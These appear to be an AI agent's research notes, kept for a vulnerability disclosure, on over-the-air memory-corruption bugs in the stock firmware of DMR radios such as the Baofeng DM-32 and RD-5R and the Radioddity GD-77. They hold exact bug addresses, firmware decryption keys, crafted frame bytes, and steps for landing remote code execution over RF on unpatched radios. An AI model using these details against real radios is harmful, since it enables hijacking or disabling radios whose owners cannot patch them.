**COULD NOT OBTAIN / FOLLOW-UP:** firmware for DM-1701/DM-1801/DM-5R/DR-1801UV is CPS-only (no standalone
image); UV-32 (CPS v1.4.7) arch unverified — flag for follow-up; DM-15/DM-7 not listed on the page.

Method recap: vuln_sig_search.py <stock.bin> <stockbase> <target.bin> <targetbase> <targetfilestart> — matches
the stock bug-site opcodes against another image, wildcarding pc-relative bytes; reports the relocated VA.
Reusable for future firmware versions/models (e.g. a fixed build would NOT match the uncapped-counter bytes).

**BROADENED RX-chain memory-corruption hunt (2026-11-25, 3 background agents, per radio class) — NOT just the DM-32 1:1 check.** Reports in baofeng_fw/RX_HUNT_*.md; consolidated in parser_audit/DM32_FAMILY_BOUNTY_SUBMISSION.md §4a.
- **DM-32/DM-32UV (C-SKY/HR_C7000):** the two confirmed OTA RCE bugs (only confirmed class).
- **RD-5R (HR-C6000):** `.sgl` DECRYPTED via the user's hint (OpenGD77 bin2sgl cipher `plain=ROL8(~enc,3)^EncTable[shift]`, seed **0x7D54** by min-entropy brute force; nominal 0x306E failed) -> rd5r_decrypted.bin (491521 B). Arch corrected: **NXP Kinetis MK22 Cortex-M4F + MQX, flash@0** (NOT STM32; separate codebase from OpenGD77 + DM-32). TWO UNCONFIRMED candidate leads, same bug CLASSES: R1 (moderate) fn 0x3FE90/append 0x3FFAA — reassembly offset [struct+0x1F4] += 0x1F/record, no local cap (bug#2 shape); R2 (low-mod) 0x2D310 — memcpy clamped to transport cap 0x190 not sizeof(dst) (bug#1 shape). Need Ghidra/IDA + RAM map to confirm/clear; subsystem otherwise mostly defensively coded. Scripts: scratchpad/scripts/sgl_decrypt.py etc.
- **DM-1701, DM-1801 Pro:** firmware NOT in the CPS (x86 PE only) and not downloadable -> needs HW dump.
- **DR-1801UV (Auctus A6 = MIPS32 microMIPS):** firmware not distributed -> OTA path needs a HW flash/debug dump; only a wired-USB host-protocol lead.
- **Analog UV-series:** classic UV-5R = 8-bit ELAN EM78 OTP (no image; Harvard -> shellcode RCE impeded but code-reuse/DoS plausible, NOT "DoS-only" per [[harvard-overflow-impact]]; UV-5X3 remote DTMF stun/kill is the untested overflow spot). New color gen (BF-F8HP PRO/UV-25/UV-17) = ARM Cortex-M, plaintext .kdhx; F8HP PRO V0.53 analyzed -> no confirmed unbounded OTA copy; open lead = GPS-over-DTMF group parser fcn.08003e54.
**Next unblocked step:** Ghidra/IDA pass on rd5r_decrypted.bin (Kinetis MK22, flash@0) to confirm or clear R1/R2 — the best shot at a second confirmed bug family.

**R1 CONFIRMED (2026-11-25) — SECOND confirmed bug family (RD-5R).** Static (Ghidra 12.0.4) + dynamic
(qemu-system-arm 11.1.3, Cortex-M4, -M mps2-an386) both done. fn 0x0003fe90 received voice-LC "type-1"
branch: `memcpy(struct + *(u32*)(struct+0x1F4) + 0x5a, src, 5); *(u32*)(struct+0x1F4) += 0x1F` — NO cap;
struct base *(0x40608)=0x1fffacb0, counter struct+0x1F4. Shim emu_rd5r/rd5r_r1_shim.py single-stepped the
real block (0x3ff80-0x3ffc0, memcpy bl@0x3ffaa emulated): 60 type-1 bursts -> offset 0..1860 (+31, no cap)
-> chosen-byte write 1640 B past struct base. CWE-787 unbounded STRIDED OOB write (DoS/adjacent-corruption;
the 31-byte stride steps OVER the counter so it is NOT the DM-32 self-hijacking write-what-where — RCE
depends on the clobbered global). Shim relocates struct to writable SRAM_U (SRAM_L 0x1fffacb0 is read-only
in mps2); OTA delivery+FEC are hardware concerns. R2 (0x2D310) = candidate/low (surrounding copies bounded).
Analog **BF-F8HP PRO: both leads CLEARED** by a full Ghidra 201-fn audit (GPS-0x08003e54 = display code;
DTMF->ANI = fixed 3-symbol into 15-B via 11-B-capped lookup) — decompiler-backed negative. Tooling: ghidra
12.0.4 + qemu-system-arm 11.1.3 (brew); ARM harness ~/Documents/dm32_mi_research/emu_rd5r/.
SCORECARD: CONFIRMED OTA mem-corruption = DM-32 + DM-32UV (C-SKY, both bugs) AND RD-5R (R1, strided OOB).

**DM-1701 obtained + decrypted + CLEARED (2026-11-25, user supplied the CPS zip).** FW V02.03 = TYT
"OutSecurityBin" wrapper (0x80 header + region table + data@0x100, regions XOR'd with a 1024-byte key).
Needs the DM-1701-SPECIFIC key = **radio_tool ciphers/dm1701.bin** (starts 3a 04 74 ad...; md380tools
MD380/MD2017 keys FAIL). Decrypt: data=file[0x100:0x100+0x139400]; data[i]^=key[i%1024]; code region =
blob[0x5D400:+0xDC000] -> base 0x0800C000 (STM32F405 Cortex-M4 + HR-C6000; VT SP=0x20003618 reset=0x080E3F81).
Full Ghidra RX audit (RX_HUNT_DM1701.md) CLEARED all 6 candidate classes (TA len+idx<0x1C; DMR data cursors
wrap 0x1008/0x2010 bounded; message store len clamped <0x1001 into 0x1000 slots; SMS/GPS fixed 0x40; all 52
memcpy callers bounded; strcpy=strdup) -> NO DM-32/RD-5R-class bug; bounded design. Decrypted artifact copied
to baofeng_fw/dm1701_fw_user/dm1701_code.bin. SCORECARD unchanged: confirmed = DM-32/DM-32UV + RD-5R R1;
cleared = DM-1701, RD-5R(else), BF-F8HP PRO analog; still not obtainable = DM-1801 Pro, DR-1801UV, classic UV-5R OTP.

**GAP-CLOSURE (2026-11-25) — RD-5R upgraded to a SECOND, STRONGER bug; DM-1701 + F8HP PRO fully cleared.**
- RD-5R R1-C (contiguous variant) CONFIRMED: fn **0x00040628** (DMR rate-1/2 & 3/4 data-block reassembler,
  struct 0x1FFFACB0): per received block `offset = blocksize*(rx_seq>>1)` (0x40750 muls; 0x40756 str
  [struct+0x1F4]) or `offset += blocksize`, then `memcpy(struct+0x5A+offset, rx, blocksize)`
  (0x4077A/0x406E4/0x40E40), NO cap. Block count struct+0xC = received 7-bit field (0-127); buffer
  struct+0x5A=0x1FFFAD0A is [0x5A,0x1EC)=402B; a received byte drives offset to 22*127=2794 -> writes up to
  ~2.8KB past the buffer, and the write OVERRUNS its own counters at struct+0x1EC/0x1F4 (counter-in-written-
  range) -> the DM-32 bug#2 WRITE-WHAT-WHERE escalation, not just R1's strided DoS. CWE-787/123. So RD-5R
  carries the full bug#2 class. RD-5R R2 (0x2D310) CLEARED (cap <0x190 into a 400B dst). RD-5R CSBK CLEARED
  (fixed 12B).
  - **R1-C now DYNAMICALLY SHIMMED (2026-11-25), emu_rd5r/rd5r_r1c_shim.py** (qemu-system-arm, Cortex-M4,
    -M mps2-an386). Single-stepped the real write block 0x40744-0x4077e (struct relocated to writable SRAM_U
    by patching flash literal **0x412ac**; memcpy BL emulated). (A) one block rx_seq=254/blocksize=22 -> offset
    2794 (=22*127, no cap), 22 attacker bytes landed 2392B past the 402B buffer end; (B) one block
    rx_seq=82/blocksize=10 -> offset 410 steers the write EXACTLY onto the offset counter struct+0x1F4, which
    then holds attacker bytes `de ad be ef` = single-shot WRITE-WHAT-WHERE on the real core. So R1-C is no
    longer static-only; it is the stronger, single-shot sibling of R1 (which needs a 60-burst march).
- DM-1701 ALL CLEARED (confirmed): CSBK = single 12B PDU, shared consumer FUN_080414F0 clamps 0x1008->0x1000
  into 0x1000 slots; C2 buffer 0x20008528 firmed WRAP-bounded (0x1008=152*27, 0x2010=304*27, no overshoot;
  corrects the earlier wrong "<=26B overshoot"); reassembler FUN_08044D34 is wrap-bounded (NOT accumulate) ->
  does NOT share the RD-5R bug. Residual: dedicated CSBK-opcode parser not isolated; 2nd-reassembler search
  not exhaustive.
- BF-F8HP PRO (analog) 3 gaps CLEARED: whole-image census = only 3 append primitives, none radio-fed (no
  unbounded received-DTMF capture loop); the 2 un-decoded helpers = inline data/display (not RX sinks); the
  variable-len DTMF copy is codeplug/SPI-NOR-sourced on the TX path (not OTA).
SCORECARD (updated): CONFIRMED OTA memory-corruption = DM-32/DM-32UV (bug#1 + bug#2, C-SKY) AND RD-5R
(R1 strided OOB + R1-C contiguous write-what-where, Kinetis) — **both RD-5R variants now dynamically shimmed
on a real Cortex-M4**. CLEARED: DM-1701, RD-5R R2, all analog obtainable.
Not obtainable: DM-1801 Pro, DR-1801UV, classic UV-5R OTP.

**FW 049 STILL VULNERABLE to BOTH overflows (2026-11-26).** Pulled the M7OCM archive (github.com/M7OCM/DM-32UV,
firmware in BRANCH `DM-32UV-Firmware-(most-common)`) — update files are "BFUV32-V2" containers (cleartext code,
base VA **0x0300C000, image at file+0x100**; NOT raw XIP). Ran vuln_sig_search.py (reloc-invariant opcode match)
stock=our GD25080ETIG.BIN (which is actually fw **032**, per its embedded string) base 0x03000000:
- **DM32.01.01.046**: bug#1 memcpy + bug#2 inner block both MATCH (validates method on the bench-radio line).
- **DM32.01.01.049**: bug#1 (addAprsRecord memcpy) + bug#2 (`off+=len; st` uncapped counter) both MATCH,
  byte-identical opcodes; AND the bug#1 `len<=600` clamp core (`40 8c 03 ea 57 02 8c 64 04 08 96 33 62 43 60 ac`
  @ VA 0x305e13c) is byte-identical in 049 = still caps at 600 not the ~80B record. => **049 does NOT fix either
  memory-corruption bug.** So 049 = AES constant-IV crypto bug FIXED (forum on-air test, verified [[dm32uv-cps-serial-protocol]]
  context) but the APRS/voice-LC OVERFLOWS are UNTOUCHED. Tested the .01.01.049 line (bench-radio lineage);
  the forum's crypto test was on the DM32.NRF.01.049 board variant (same version, not yet overflow-checked).
  Isolated analysis dir: ~/Documents/dm32_049_analysis/ (untrusted .bin, read-only). M7OCM archive also has
  032/037/039/040/046/047/049 (.01.01 line), .01.02.046, .L01.048, NRF_049, Fanti_049, + OpenUV008 flasher.

**CROSS-VENDOR LINEAGE (corrected 2026-11-26).** TWO distinct vulnerable code lineages, NOT one:
- LINEAGE A = "C-SKY DMR": CK803S + HR-C7000 + DP570UV firmware. CONFIRMED = Baofeng DM-32 + DM-32UV only.
  NARROW/Baofeng-specific. NOTE: "UV008"/OpenUV008 is the DM-32's OWN platform codename (the open-fw flasher),
  i.e. the SAME radio — NOT the Zastone UV008 (earlier "Zastone UV008 / Unihertz Atom XL siblings" claim was a
  conflation; Atom XL is a MediaTek Android phone w/ a separate DMR module — unverified). HR-C7000 barely
  documented publicly. Possible Dahua DH4570 OEM = UNVERIFIED.
- LINEAGE B = HR-C6000 + ARM Cortex-M4 (NXP MK22 / STM32), the OpenGD77 reference-design family (NOT C-SKY).
  CONFIRMED = Baofeng RD-5R (stock). CANDIDATES (share baseband + OpenGD77 code heritage, each own stock fw,
  multi-vendor = the real "not just Baofeng"): Radioddity GD-77 (=TYT MD-760), GD-77S, Baofeng DM-1801/DM-1801
  Pro, DM-5R. CLEARED = DM-1701 (STM32/HR-C6000). So C-SKY is the key for lineage A (narrow); the broad
  cross-vendor exposure is lineage B (HR-C6000).

**049 sweep + RD-5R pipeline (2026-11-26 autonomous pass).** Swept ALL 11 M7OCM images 032..049 (incl.
NRF_049 = the forum's crypto-tested build, + Fanti_049, .01.02.046, .L01.048): bug#1, bug#2, AND the
<=600 clamp PRESENT/byte-identical in every one -> 049 fixes crypto IV only, NOT the overflows. Full table:
~/Documents/dm32_049_analysis/FW_SWEEP_FINDINGS.md. RE-ESTABLISHED the RD-5R .sgl decrypt: OpenGD77 cipher
from open-ham/OpenGD77 tools/bin2sgl/bin2sgl.c (decrypt d=ROL8(~e,3)^Table[shift++], 32KB table wrap 0x7FFF,
per-model start GD77 0x0807/GD77S 0x2a8e/DM1801 0x2C7C/RD5R nom 0x306e; my RD-5R .sgl needed start 0x7D54,
header 1068B, body 0x78001); scratchpad sgl2bin.py -> rd5r_decrypted.bin VALIDATED (vec table + 0x1FFFACB0;
bug block @0x40744 byte-exact: muls; str.w r0,[r1,#0x1f4] uncapped; bl memcpy). GD-77 obtain BLOCKED
(gd-77.s3.amazonaws.com listing AccessDenied, firmware zip behind JS) — to confirm GD-77/GD-77S/DM-1801/DM-5R
siblings: get the stock .sgl, sgl2bin.py (brute start offset via vec-table validity), reloc-invariant Thumb-2
search for the RD-5R bug block. Tools cached in scratchpad: sgl2bin.py, batch_sweep.py, bin2sgl.c.

**GD-77 stock CONFIRMED = cross-vendor lineage B (2026-11-26).** Obtained STOCK GD-77_V4.3.3.sgl (Radioddity
CPS+FW bundle zip from gd-77.s3.amazonaws.com), decrypted via OpenGD77 cipher — key recovered by brute-forcing
the single effective offset e=0x3155 (zero-byte density; plaintext[p]=ROL8(~sgl[p],3)^Table[(p+e)%0x7FFF]);
output is real Thumb-2 (scratchpad brute_e.py, search_gd77.py). GD-77 has the IDENTICAL reassembler struct
(str.w#0x1F4=6, ldrb#0x3B=10, addw#0x5A=4, 5 clusters — same as RD-5R) and the bug block RD-5R@0x40744 ==
GD-77@0x412cd is **148 contiguous byte-identical bytes** incl. the uncapped `str.w r0,[r1,#0x1F4]` + memcpy —
i.e. the exact code dynamically proven as RD-5R R1-C write-what-where. => Radioddity GD-77 stock carries the
same bug as Baofeng RD-5R; lineage B is cross-vendor confirmed (not just candidate). OpenGD77 (open replacement,
open-ham/OpenGD77 HR-C6000.c) does NOT share it — it reads DMR into DMR_frame_buffer in FIXED 27B/12B chunks,
no accumulating offset; the bug is a VENDOR STOCK defect, not in the clean-room open firmware. GD-77 image +
tools in ~/Documents/dm32_049_analysis/gd77/.

**LINEAGE-B FAMILY SWEEP COMPLETE (2026-11-26 autonomous).** Uniform pipeline sgl_pipeline.py (zero-density
decrypt + struct-offset fingerprint + masked RD-5R bug-block match) over public Radioddity/Baofeng CPS+FW
bundles. ALL VULNERABLE (identical fingerprint 6×str#1F4 /10×ldrb#3B /4×addw#5A /5 clusters + bug-block hit):
RD-5R V2.0.9 & V2.1.6; GD-77 V3.2.2 & V4.3.3; GD-77S V1.3.0. **DM-5R = RD-5R (SAME FCC ID 2AJGM-DM5R)** =
confirmed by identity. DM-1801 (original v1) = strong candidate (same HR-C6000/MK22 codebase as its twin
GD-77; OUTPUT_MODE_DM1801 in bin2sgl) but stock .sgl NOT publicly archived (Baofeng posts CPS only) — binary
obtain-gap. **DM-1801 Pro: CPS v1.60 bundle EXTRACTED+inspected 2026-11-26 (dig/dm1801pro/cps.zip -> "CPS DMR
Radio Setup v1.60.exe", 23 PE components+config, no exec): NO firmware bundled; "Firmware Upgrade" loads a
SEPARATE unobtained file. CPS is MULTI-MODEL (resource enum 0=HRC6000 / 1=HRC7000), so the CPS version does
NOT establish the baseband -> the earlier "likely C-SKY lineage A" inference is NOT supported; still unconfirmed,
obtain-gap stands.** Every firmware version tested per model is vulnerable; no fixed
build seen. Consolidated writeup: ~/Documents/dm32_049_analysis/ADVISORY_DMR_MEMORY_CORRUPTION.md (+ FW_SWEEP_
FINDINGS.md, ZERODENSITY_KEY_RECOVERY.md). Firmware bundles + decrypts in dm32_049_analysis/family/. SCORECARD:
CONFIRMED (binary) = DM-32/DM-32UV (bug#1+bug#2, C-SKY) AND RD-5R+DM-5R+GD-77+GD-77S (HR-C6000); DM-1801 v1 =
candidate; cleared = DM-1701, OpenGD77(open), analog; separate/flagged = DM-1801 Pro.

**GD-77 DYNAMIC PoC BUILT (2026-11-26) — emu_gd77/ committed (f963b25).** Overflow executed on GD-77 V4.3.3's
OWN firmware bytes on real Cortex-M4 (qemu-system-arm mps2-an386). KEY: gd77_decrypted.bin has an ODD 0xB89
.sgl-residual PREFIX; strip it (body=img[0xB89:], load as -kernel at 0) and the reassembler sits at the SAME
addrs as RD-5R (entry 0x40744, literal 0x412ac=0x1FFFAC18, str#1F4 0x40756, addw#5A 0x40774, bl memcpy 0x4077a).
Reused rd5r_r1c_shim verbatim w/ GD-77 body. CASE A: DBSN=254,blocksize=22 -> offset 2794 uncapped -> 2392B
past 402B buffer. CASE B: DBSN=82,blocksize=10 -> dst=struct+0x1F4 -> counter=0xEFBEADDE = write-what-where.
craft_frames.py emits on-air logical blocks (hdr 42 01 16 + 7e c0..d5 ; hdr 42 01 0a + 52 de ad be ef..).
qemu mps2: -kernel <body> at 0 (NOT -device loader + dummy, that overlaps); flash@0 writable, 0x20000000 SRAM_U
writable, 0x1FFFxx read-only (relocate struct). capstone in user site-packages (DON'T run analysis w/ python -I).

**SCOPE EXPANDED (2026-11-26, 2 research subagents, commit fc41931).** Lineage-B aliases: GD-77=TYT MD-760,
GD-77S=TYT MD-750, DM-1801=DM-860, RD-5R=DM-5R/"BF-5R". STRONG CANDIDATES (same MK22+HR-C6000 OpenGD77 platform,
stock Dm-1801-V1.1.x.sgl OBTAINABLE, not yet re-verified here): DM-1801 V1 + DM-1801A V1 (V1 HW ONLY; 2022 rev
is non-MK22). CARVE-OUT (over-scoping guard): STM32F405+HR-C6000 = DIFFERENT MCU+codebase = MD-UV380/RT-3S,
MD-9600/RT-90, DM-1701/RT-84, MD-2017/RT-82 (need own audit; DM-1701 already cleared). Teardown-needed: Ailunce
HD1, MD-2017, DM-1702. Lineage-A: enumerate by DP570UV PSEARCH handshake NOT chip; HR-C7000=Hongruan/Dahua
DH4570; GD-88=Kydera DR-880UV. NO public disclosure of this bug class exists (novel). Firmware src: radio_tool
(v0l) unwraps .sgl; M7OCM/DM-32UV archive; va3bpf/OpenDMR dm32_dump.py dumps stock DM-32 over SPI.

**PUSHED TO DISCLOSURE REPO + boundary checks (2026-11-26, user said confirmed-by-binary/source only).**
Committed/pushed to BAOFENC_MEMORY_CORRUPTION_RESEARCH (dm32_mi_research git tree): ADVISORY_DMR_MEMORY_
CORRUPTION.md (confirmed-first; unconfirmed segregated) + firmware_sweep/ (FW_SWEEP_FINDINGS.md, ZERODENSITY_
KEY_RECOVERY.md, tools sgl_pipeline/sgl2bin/brute_e/batch_sweep/search_gd77/analyze049). Commits be20228,
444041e, 01364fe. NO binaries committed (gitignore verified each time). Exact confirmed fw versions: GD-77
V3.2.1/3.2.2/4.3.3; GD-77S V1.2.0/1.3.0; RD-5R V2.0.9/2.1.6; DM-32UV 032..049 + variants.
**GD-88 binary-checked = NOT the bug:** Radioddity GD-88 firmware (public bundle, two raw .bin) uses the
HR-C7000 baseband via **libHRC7000Lib_V1.0.16.a** but a DIFFERENT firmware codebase (not DP570UV monolith);
batch_sweep found DM-32 bug#1/bug#2/clamp ABSENT and HR-C6000 reassembler fingerprint 0 => carries neither
known bug. Proves lineage A is DP570UV-FIRMWARE-specific, not "any HR-C7000 radio" (chip != vuln). GD-88's
OWN RX code audit STARTED (2026-11-26, user greenlit). DM-1801 Pro CPS bundles NO
firmware; pre-2022 DM-1801 stock image not on Baofeng/GitHub/archive.org -> both stay UNCONFIRMED (not claimed).

**GD-88 DEEP AUDIT (2026-11-26) — infra built, NO new bug found/claimed.** GD-88 = C-SKY v2 / uC/OS-III /
HR-C7000, XIP base 0x03000000, parts A+B contiguous (B maps @0x030cdfb0). Boot map (reset handler @0x03000000):
.data XIP 0x307e290->RAM 0x18000800..0x180050b8; **.ramfunc XIP 0x30b404c->RAM 0x10000..0x34764 (149KB)**;
.bss 0x34764..0x50bd0; modem MMIO 0x11000000 (=0x88<<21). Built a **standalone C-SKY v2 disassembler** (wraps
QEMU disas/csky.c + my harness; no csky-objdump/LLVM/capstone CSKY existed) -> scratchpad/cks_dis/ and committed
to repo firmware_sweep/cky_disasm/ (reusable for ALL C-SKY DMR fw). Disassembled XIP (220k insns) + reconstructed
RAM .ramfunc (56k insns) + callgraphs (csky.py works on the output). Surveyed RAM: top leaves = uC/OS-III mutexes
(not memcpy); DM-32 clamp(600)/indexed-reassembly signatures ABSENT. **TRACE COMPLETED 2026-11-26 (keep-tracing):**
disassembled the FULL image (XIP 0x03000000..0x03134080, 220k+273k insns; prior pass only reached 0x3088000).
VBR=0x10000 (vector table heads .ramfunc; ISRs in XIP, so RX path is XIP-resident). HR-C7000 driven over
**bit-banged GPIO SPI** (WriteReg worker=RAM 0x240e8 wrapped by 0x300a59c x522; GPIO base 0x14110000; 0x23cd0=NOP
delay); only control regs via MMIO (0x110003b0=RX/TX enable bits). DMR core state = mega-struct @0x4e580 (.bss).
DMR-data debug logging COMPILED OUT (dataheader/databody/g_RxRecord strings exist but 0 code refs). **Reached the
received-LC/data reassembler functionally (= DM-32 bug#2 class) and POSITIVELY CLEARED it:** live slot proc RAM
0x26ef8; memcpy=RAM 0x282b4 (byte len) copies 72B from 0x4fe18 to 0x4ff38+struct[6611]; write-offset struct[6611]
is RESET per frame + gated by fragment counter struct[0x1734] bounded `cmplti 3` (fixed 3-fragment superframe) ->
bounded by fixed frame geometry, NOT by received length; data-packet path uses alloc-matched buffers (malloc len=
global>>3). NO indexed-scaled reassembly store anywhere in 1.26MB. Verdict: NOT vulnerable to known DM-32/GD-77
bugs (confirmed) AND reassembly layer positively cleared; new overflow neither found nor claimed. Only residual =
post-reassembly SMS/UDT persist-to-flash step (not separately traced). Writeup: dm32_049_analysis/GD88_AUDIT.md +
repo firmware_sweep/GD88_AUDIT.md. Repo commits: ...0955727,b6ae32c,c05dc17 (BAOFENC_MEMORY_CORRUPTION_RESEARCH).
Isolated analysis in ~/Documents/dm32_049_analysis/ (dig/gd88, family/, fw_archive/, gd77/ -- all binaries local only).

**DP570UV CROSS-BRAND HUNT (GitHub, 2026-11-26) + binary verify:** DP570UV is DM-32/DM-32UV internal model string
(PSEARCH handshake; substring-accept DP570/DM32/DM-32 => rebadges work). NEW confirmed-vulnerable: HR-Vocoder
branch DM32.00.* (awkaplan/dm32uv-re: DM32.00.01.048.bin + progmem_stock_DP570UV_FULL.bin -> bug1+clamp VULN);
FT-399DMR (Taiwan rebadge via rowa.com.tw = DM32.NRF.* builds = my NRF_049) + "Fanti" (DM32.NRF.02.049 = my
Fanti_049) -> bug1+clamp VULN. bug2 exact-VA sig shifts in 00.*/NRF/raw-progmem layouts (reloc artifact, use
reloc-invariant matcher; prior runs confirmed bug2 in NRF/Fanti). NEW candidate: Baofeng DM-36 (answers DP570UV,
same CPS1.60/DM-3x driver, fw str DM36.NRFB.01.020; NO image found). Regional SKUs DM-32E/DM-32C = ROW codebase.
UV-32 DOWNGRADED to unlikely (analog/FM-only, no DMR RX). GD-88/RT-73/DB25-D stay OUT (Kydera codebase). FW archives:
M7OCM/DM-32UV, awkaplan/dm32uv-re, rogerclarkmelbourne/DM32, Chicago-Offline/dm32-info. Commit: DP570UV-scope.

**RX-PRIMITIVE WIDENING (beyond memcpy, 2026-11-26, bulk_audit/RX_PRIMITIVES.md):** %n format-string WRITE
primitive = NONE across all fw (every %n is a data artifact). sprintf/%s sinks concentrate in C-SKY radios (GD-88
~79, RT-73/DB25-D ~55, GD-77 9, RD-5R 8, DM-32 3) = candidate overflow sinks, per-caller trace PENDING. strcpy:
GD-77=0, RD-5R has real strcpy@0x29910; AnyTone parser helpers bounded (bfi + cmp#0x41 index). OOB-indexed-store =
the known DM-32 bug2 / GD-77-RD5R reassembler class; AnyTone(cmp#0x41)+GD-88(cmplti 3) bound it. No NEW confirmed
bug this pass; open surface = C-SKY sprintf concentration + RD-5R strcpy (does recv callsign/alias/SMS reach them
unbounded? = next deep per-caller pass). Tools: bulk_audit/{fmtscan.py,strcpy_scan.py}. Full primitive taxonomy in
RX_PRIMITIVES.md (incl. int-overflow-malloc, signed-len confusion, off-by-one, alloca, UAF/double-free, type
confusion, ring-wrap, attacker-controlled-format).

**C-SKY sprintf SINK TRACE COMPLETED (2026-11-26):** method = resolve every code ref (pool word / grs / dropped-lrw
pool target) RESTRICTED to real .text (<0x3076000 for GD-88; linear sweep decodes rodata-as-code = spurious refs,
must exclude). Validated: 128 of GD-88's 11533 strings code-referenced (method sees live strings). RESULT: GD-88/
RT-73/DB25-D = 0 of 79 %s sinks code-referenced = ALL DEAD (compiled-out logging: stk/BlockChk/Sem Pend/IAP/Gyro/
ErrRt/textdisp). DM-32 (base 0x0300C000, file+0x100) = 3 %s, only live one is "%sKM/H" (local speed display, NOT
received). => NO reachable C-SKY sprintf received-data sink; no %n write primitive anywhere. Tools bulk_audit/
csky_sinks/{liveness,live2,live3}.py.

**FULL IMPACT MATRIX WRITTEN: IMPACT_MATRIX.md (repo root, pushed).** Brand|model|rebrand/remodel(same fw/hw) x bug
classes (mem-corruption A1/A2/B/idx/spf/scp/%n + crypto IV/MIr/BPo/sgl), 6 platforms, confirmed/absent/candidate
per cell + cross-ref summary. This is THE consolidated deliverable for the disclosure.

**CORRECTIONS (user, 2026-11-26):** (1) Format-string bug = printf/syslog/sprintf with a VARIABLE/received FORMAT
arg (CWE-134), NOT %n in static strings (that was the wrong signal; %n hits were data artifacts). Checked: C-SKY
printf fn = GD-88 0x306d204 is DEBUG-FLAG-GATED (early-return when logging off) + formats the DEAD debug strings via
vsnprintf 0x306ce0c => no production format-string-injection sink. %s-into-fixed-buffer already cleared (C-SKY sinks
dead/local). (2) IMPACT_MATRIX.md rebuilt to catalogue ALL 13 mem-corruption classes M1-M13 (rx-memcpy, rx-index/WWW,
strcpy, sprintf-%s, fmt-arg, sscanf, int-ovf-alloc, signed-len, off-by-one, alloca/VLA, UAF/double-free, type-
confusion, ring-wrap) + 4 crypto, each with HONEST coverage. CONFIRMED classes = M1 (DP570UV bug#1) + M2 (DP570UV
bug#2 / HR-C6000 reassembler B). NOT-systematically-swept (coverage gaps, flagged): M6 sscanf, M7 int-ovf-alloc
(GD-88 alloc-to-fit only), M8 signed-len, M9 off-by-one, M10 alloca, M11 UAF/double-free, M12 type-confusion, M13
ring-wrap (AnyTone ring 0x7FF-masked=safe). Tool: bulk_audit/csky_sinks/fmtarg.py.

**M6-M13 SWEEP DONE (2026-11-26, reality not gaps; tools bulk_audit/csky_sinks/{arm_sweep,csky_sweep}.py):** swept
DM-32+GD-88 (C-SKY) + GD-77+RD-5R+MD-UV380+AnyTone+CS800D (ARM). NO new confirmed bug in any of M6-M13. M6 sscanf:
no scanf/free/strtok symbol in any image => none. M7 int-ovf-alloc: GD-88 allocs bounded/to-fit => none. M8
signed-len: signed copy loops ubiquitous (GD-77 103/RD-5R 154/AnyTone 979 = ordinary for-counters, NOISE), none
isolable. M9 off-by-one: none beyond M1/M2. M10 alloca/VLA: ARM=0 (fixed frames); GD-88's 4 BOUNDED (andi #0x1FC=508
cap @0x3049668; stack-clash page-probe @0x305f27e); DM-32's 12 = DATA-decoded-as-code artifacts (.long/mulsh r2,sp)
=> none. M11 UAF/double-free: no free symbol, fixed/managed buffers => none found. M12 type-confusion: DMR data-type
dispatches validate tag (GD-88 cmplti 3, AnyTone cmp#0x41) => none. M13 ring-wrap: and-masks=field ops, AnyTone ring
0x7FF-sized OK => none. CONFIRMED mem-corruption classes stay M1(DP570UV bug#1)+M2(DP570UV bug#2 / HR-C6000 reassembler
B). IMPACT_MATRIX.md section 0 = per-bug-class vulnerable vendor/model summary. DM-32 .dis now at csky_sinks/dm32_046.dis.


---

<a id="doc-firmware-memory-notes-dm32-clean-stock-landing-md"></a>
## Firmware/memory_notes/dm32-clean-stock-landing.md

---
name: dm32-clean-stock-landing
description: "Why bug#2 OTA doesn't land blind on clean-stock Radio B (no debuglink), and the proven fix"
metadata:
  node_type: memory
  type: project
  originSessionId: 7fe117e1-5c68-45db-b27e-ff505021e2b9
  modified: 2026-12-02T06:24:01.355Z
---

Landing the DM-32 bug#2 OTA write on the **clean-stock Radio B** (DMR ID 1, no debuglink, bladeRF, port 83420) — blind, with only an on-radio oracle. Investigated 2026-12-02 after the serial-flag (`retries=0`) runs returned zero bytes across 46 frames.

**Geometry is RULED OUT (binary-proven).** `cmp -l m7ocm_mods/restore_stock_032_app.bin m7ocm_mods/real_patched_032_app.bin` = only 585 differing bytes, ALL at file offset ≥0xB49A7 (the idle-loop `bsr` trampoline + the appended 681B debuglink blob at 0x0e1080). Everything below 0xB49A7 — the reassembler (0x03024fd8) and every struct-base reference — is byte-identical. So `0x3bfd4`, `V_for`, `0x43000`, `0x423ec` are the SAME on both radios. (This answers the "QEMU check the memory geometry" question more rigorously than an emulator would. The old "V/STRUCT math identical for both radios" assumption is now PROVEN, not assumed.)

**UART0 is RULED OUT.** Disassembled the debuglink blob (`csky-elf-objdump`, vma 0x030e1080): its UART handlers only touch `(r3,0x14)`=LSR and `(r3,0x0)`=data — NO baud/config writes. The blob does NOT init UART0; it relies on UART0 already being up. That aliveness comes from the stock code that's byte-identical on Radio B, so UART0 is live during normal op on clean stock too. The flag stub's UART0 writes WOULD reach the digirig — if the exploit ran.

**SOLE blocker = reassembler FREEZE + no reset on clean stock.** A `retries=0` self-completing frame only self-clears the stuck output counter (0x3c358) if EVERY block is received; one dropped block over RF freezes it, and the firmware ignores all later packets until reboot. On Radio A every landing used the debuglink `reset_struct()` between tries. Clean stock has no debuglink → the first imperfect frame poisons the whole power cycle → "brute over and over" into one uptime cannot work (confirmed: 46 frames, 0 bytes).

**THE FIX (proven path, not yet fired blind on B):** `exploit/run_rf_rce.py` landed on Radio A with **`retries=4` (confirmed-data) / `reps=2` / `screen_content`** and NO reset_struct — because confirmed-data re-requests missing blocks → the message COMPLETES → no freeze, and the 56B `ledmix` stub is small enough to avoid the counter-race (the race only breaks the 94B flag). So: `exploit/clean_stock_led_rce.py` (staged) = that exact path, blind, dst=1, LED as oracle (alternating RED/GREEN ~1s = RCE; power-cycle to clear). Earlier LED attempts on B likely failed because they used the buggy hand-rolled `dm32_led_exploit.py` or the retries=0 path, not this one.

**Serial flag on clean stock:** the 94B flag needs retries=0 (freezes) → either shrink the flag stub under ~56B so retries=4 carries it, or reboot-gate single retries=0 shots. See [[dm32-live-injection-findings]], [[dm32-bug2-rf-write-recipe]] (recipe doc), [[dm32-stock-debuglink-patch]].


---

<a id="doc-firmware-memory-notes-dm32-exploit-primitives-ucos-md"></a>
## Firmware/memory_notes/dm32-exploit-primitives-ucos.md

---
name: dm32-exploit-primitives-ucos
description: "DM-32 exploit primitives re-modeled for µC/OS-III (the stock/testbed RTOS), not the FreeRTOS they were proven on"
metadata:
  node_type: memory
  type: reference
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
